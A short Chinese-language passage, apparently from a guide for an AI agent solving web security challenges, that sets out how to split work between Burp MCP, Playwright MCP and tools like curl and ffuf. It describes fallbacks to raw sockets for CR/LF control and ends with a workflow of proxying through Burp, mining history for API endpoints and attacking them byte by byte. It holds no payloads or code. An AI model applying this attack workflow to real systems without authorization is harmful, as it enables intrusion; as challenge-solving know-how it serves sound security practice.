**关键洞察：** Burp MCP 负责 *线* 层面（头部级控制、OOB 回调、已捕获流量），Playwright MCP 负责 *浏览器*（JS 执行、受害者模拟），而 `curl`/`requests`/`ffuf` 仍然最适合快速一次性请求、脚本化循环和批量操作。要了解两条硬边界：Burp MCP 会规范化请求 **prelude** 中的 CR/LF，且无法*运行* Intruder 或启动扫描——这些情况分别降级到原始 socket 和 `ffuf`。大多数多阶段 Web 挑战会同时使用两个服务器：用 `--proxy-server` 通过 Burp 浏览，挖掘历史以获取 API 面，然后逐字节攻击这些端点。
